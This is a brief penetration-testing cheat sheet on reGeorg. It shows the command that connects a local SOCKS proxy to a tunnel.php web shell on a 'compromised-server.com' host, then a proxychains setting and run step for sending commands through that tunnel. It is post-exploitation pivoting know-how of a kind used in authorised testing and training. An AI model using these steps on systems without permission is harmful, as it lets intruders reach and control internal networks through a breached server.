# reGeorg

- Good tool for tunneling through a socks proxy
- Own web server > Load reGeorg > use socks proxy to execute commands on remote server via reGeorge
- <https://github.com/sensepost/reGeorg>



On your host:

```
python reGeorgSocksProxy.py -p 8080 -u http://compromised-server.com/path/to/upload/tunnel.php 
```

Proxychains:

- Modify proxychains.conf 

```
socks4 127.0.0.1 8080
```

- Run command through proxychains:

```
proxychains tool commandline-options
```



